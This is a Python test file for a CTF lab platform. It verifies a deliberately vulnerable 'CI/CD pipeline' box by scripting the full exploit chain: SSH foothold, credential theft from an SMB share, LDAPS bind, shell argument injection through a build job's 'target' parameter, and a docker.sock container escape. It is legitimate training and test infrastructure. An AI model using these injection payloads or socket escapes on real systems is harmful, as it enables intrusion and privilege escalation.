"""Phase 26 verification: domainzero-god-pipeline, the God capstone of
"Domain Zero Directory" -- Docker backend only (this box's own design
needs real Docker-socket access as part of the puzzle, reusing
legendary-ferrymans-relay's own proven nested-dind isolation: the
whole stack runs inside one disposable nested Docker daemon per
instance, see registry.py's NestedDockerSpec and docker_backend.py's
_provision_nested_docker_sync).

The "ultimate domain compromise becomes infrastructure compromise"
finale: a stale onboarding credential leaked via a guest SMB share
unlocks a CI/CD pipeline dashboard (plain LDAP-simple-bind login
against the real nested AD DC, over LDAPS -- Samba's own default
policy rejects a plain-LDAP simple bind outright, same requirement
every other AD box in this project already hit). That dashboard's
"nightly-build" job has a real, unsanitized "target" parameter --
classic CI/CD argument injection, not weakened for this box -- giving
RCE on a separate runner container that has /var/run/docker.sock
mounted into it (THIS instance's own nested daemon's socket, never
the real host's). That RCE is then used to spin up a brand-new
throwaway container reaching a named volume nothing else has mounted
-- the real container-escape step, same idiom
legendary-ferrymans-relay's own host-secrets volume already
established.

Scoping note: the original one-line plan ("domain-admin creds unlock
a CI/CD runner") is deliberately reinterpreted here as a leaked
low-privilege AD service-account credential, not literal domain-admin
-- this box is a fully self-contained per-team instance with no prior
"already-compromised" state from another box, and domainzero-
legendary-domainfall already owns the real ACL-abuse-to-domain-admin
mechanic; redoing that here would be redundant, not a deeper version
of the same idea.

ad-dc and ci-runner are both internal-only on the nested pipeline-net
network with no foothold of their own -- ci-app (the published front
door) runs sshd with a fixed, discoverable "pipeline-ops" debug-shell
account (stated plainly on its own docs page, same convention as
every other multi-host box's front-door relay foothold) as the only
network path onto them at all.

10 real flags, climbing difficulty: CI dashboard recon (flags 1-2) ->
a leaked onboarding credential via a guest SMB share, reached through
the SSH foothold (flag 3) -> an authenticated LDAPS bind confirming
the credential and hinting at the real bug (flag 4) -> logging into
the dashboard and finding the vulnerable job (flag 5) -> real RCE via
the job's own unsanitized parameter (flag 6) -> confirming the stolen
docker.sock access, then the real container escape via a fresh
throwaway container reaching a volume nothing else has mounted (flags
7-10).

Real HTTP, a real SMB share, a real LDAPS bind, a real CI/CD argument
injection, a real docker.sock container escape -- no mocks. Requires
the box's 3 images already built
(ctf-boxes/domainzero-god-pipeline-{ad-dc,ci-app,ci-runner}:latest),
`docker:27-dind` and `alpine:latest` already pulled on the
orchestrator host, `sshpass` on PATH, and either a running
orchestrator reachable at ORCHESTRATOR_TEST_URL, or (default) this
test boots one in-process against a throwaway SQLite DB and the real
local Docker daemon.

Expect each provision to take 10-30s (cold nested dockerd init + 3
image loads + waiting for the nested AD DC to actually come up),
materially slower than every non-nested box's tests in this project --
same bar legendary-ferrymans-relay's own suite already accepts.
"""
import hashlib
import hmac
import os
import secrets as pysecrets
import subprocess
import time

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
# Must track config.CONTAINER_NAME_PREFIX -- a test stack using a
# different prefix (e.g. "tst-") needs these hand-built container
# names to match reality, not just assume the real deployment's "ctf-".
CONTAINER_NAME_PREFIX = os.environ.get("ORCHESTRATOR_CONTAINER_PREFIX", "ctf-")
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

BOX_ID = "domainzero-god-pipeline"
PIPELINE_OPS_PASSWORD = "Debug-Shell-77!"  # fixed/narrative -- stated plainly on the docs page
CI_VIEWER_PASSWORD = "Onboarding-Temp-2026!"  # fixed/narrative -- leaked via the guest SMB share


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _outer_container_name(team_id: int) -> str:
    return f"{CONTAINER_NAME_PREFIX}{BOX_ID}-{team_id}-outer"[:63]


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _ssh(host: str, port: int, command: str, timeout: float = 20.0):
    """The box's one network foothold -- pipeline-ops' debug shell on
    ci-app, the only path onto the internal-only ad-dc/ci-runner."""
    return subprocess.run(
        [
            "sshpass", "-p", PIPELINE_OPS_PASSWORD, "ssh",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=10",
            "-p", str(port), f"pipeline-ops@{host}", command,
        ],
        capture_output=True, text=True, timeout=timeout,
    )


@pytest.fixture
def box_instance():
    team_id = _TEAM_ID_BASE + 1
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": "docker"},
        timeout=150,
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_full_ten_flag_chain(box_instance):
    inst, secret = box_instance
    host = inst["entry_host"]
    web_port, ssh_port = _port(inst, 8080), _port(inst, 22)
    base = f"http://{host}:{web_port}"

    # Flags 1-2: plain recon on the published CI dashboard.
    index = requests.get(f"{base}/", timeout=10).text
    assert expected_flag(secret, 1) in index
    docs = requests.get(f"{base}/docs", timeout=10).text
    assert expected_flag(secret, 2) in docs
    assert "pipeline-ops" in docs  # the SSH foothold hint

    # Flag 3: through the SSH foothold (the only network path onto the
    # internal-only ad-dc host), the guest SMB share leaks the
    # ci-viewer credential.
    smb = _ssh(
        host, ssh_port,
        "smbclient -N //ad-dc/it-onboarding -c "
        "'get welcome.txt /tmp/w.txt; get ci-dashboard-access.txt /tmp/c.txt' && "
        "cat /tmp/w.txt /tmp/c.txt",
    )
    assert smb.returncode == 0, smb.stderr
    assert expected_flag(secret, 3) in smb.stdout
    assert CI_VIEWER_PASSWORD in smb.stdout
    assert "ci-viewer" in smb.stdout

    # Flag 4: an authenticated LDAPS bind (Samba's own default policy
    # rejects plain-LDAP simple bind outright) confirms the leaked
    # credential and hints at the real bug.
    ldap = _ssh(
        host, ssh_port,
        f'LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://ad-dc '
        f'-D "CN=ci-viewer,CN=Users,DC=domainzero,DC=local" -w "{CI_VIEWER_PASSWORD}" '
        f'-b "CN=ci-viewer,CN=Users,DC=domainzero,DC=local" description',
    )
    assert ldap.returncode == 0, ldap.stderr
    assert expected_flag(secret, 4) in ldap.stdout
    assert "nightly-build" in ldap.stdout

    # Flag 5: log into the dashboard with the leaked credential, find
    # the vulnerable job.
    session = requests.Session()
    login = session.post(f"{base}/api/login", json={"username": "ci-viewer", "password": CI_VIEWER_PASSWORD}, timeout=10)
    assert login.status_code == 200, login.text
    job_page = session.get(f"{base}/jobs/nightly-build", timeout=10).text
    assert expected_flag(secret, 5) in job_page

    # The gate actually gates -- no login, no access.
    anon = requests.get(f"{base}/jobs/nightly-build", timeout=10)
    assert anon.status_code == 401
    wrong = requests.post(f"{base}/api/login", json={"username": "ci-viewer", "password": "wrong"}, timeout=10)
    assert wrong.status_code == 401

    # Flag 6: the real argument injection -- "target" is meant to be a
    # hostname, but lands unsanitized in a shell command forwarded to
    # the runner container.
    inject = session.post(
        f"{base}/jobs/nightly-build/run",
        data={"target": "; cat /opt/app/data/flag6.txt #"},
        timeout=15,
    )
    assert inject.status_code == 200
    assert expected_flag(secret, 6) in inject.json()["stdout"]

    # Confirm the stolen docker.sock access actually works, then the
    # real escape: a brand-new throwaway container reaching a named
    # volume that's never mounted into any of the three containers
    # already touched -- populated once by the one-shot init container
    # during bring-up (same idiom legendary-ferrymans-relay's own
    # host-secrets volume already uses).
    docker_check = session.post(
        f"{base}/jobs/nightly-build/run",
        data={"target": '; docker ps --format "{{.Names}}" #'},
        timeout=15,
    ).json()
    assert "meridian-pipeline-ad-dc" in docker_check["stdout"]
    assert "meridian-pipeline-ci-runner" in docker_check["stdout"]

    escape = session.post(
        f"{base}/jobs/nightly-build/run",
        data={
            "target": (
                "; docker run --rm -v meridian-pipeline-host-secrets:/data alpine "
                "cat /data/escape-confirmed.txt /data/next-steps.txt "
                "/data/decommission-notes.txt /data/root.txt #"
            ),
        },
        timeout=20,
    )
    escape_out = escape.json()["stdout"]
    assert expected_flag(secret, 7) in escape_out
    assert expected_flag(secret, 8) in escape_out
    assert expected_flag(secret, 9) in escape_out
    assert expected_flag(secret, 10) in escape_out


def test_idempotent_create(box_instance):
    inst, secret = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": "docker",
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_destroy_leaves_no_orphans_on_real_host(box_instance):
    """Same permanent regression check legendary-ferrymans-relay's own
    suite already established -- destroy must leave zero nested
    artifacts (orphaned overlay2 mounts, dangling processes) on the
    real host, not just mark the instance destroyed in the DB."""
    inst, secret = box_instance
    name = _outer_container_name(inst["team_id"])

    overlay_before = subprocess.run(["mount"], capture_output=True, text=True).stdout.count("overlay")

    resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
    resp.raise_for_status()
    time.sleep(2)

    inspect = subprocess.run(["docker", "inspect", name], capture_output=True)
    assert inspect.returncode != 0, f"{name} must be gone after destroy, not just marked destroyed in the DB"

    mounts = subprocess.run(["mount"], capture_output=True, text=True).stdout
    assert str(inst["team_id"]) not in mounts, f"orphaned mount referencing team {inst['team_id']} found after destroy"
    overlay_after = subprocess.run(["mount"], capture_output=True, text=True).stdout.count("overlay")
    assert overlay_after <= overlay_before, "destroy left behind extra overlay mounts that were not there before"


def test_cross_team_flag_isolation(box_instance):
    inst_a, secret_a = box_instance
    team_b = _TEAM_ID_BASE + 2
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": "docker"},
        timeout=150,
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst_a["entry_host"], _port(inst_a, 8080)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 8080)
        index_a = requests.get(f"http://{host_a}:{port_a}/", timeout=10).text
        index_b = requests.get(f"http://{host_b}:{port_b}/", timeout=10).text
        assert expected_flag(secret_a, 1) in index_a
        assert expected_flag(secret_b, 1) in index_b
        assert expected_flag(secret_a, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret_a, 1) not in index_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
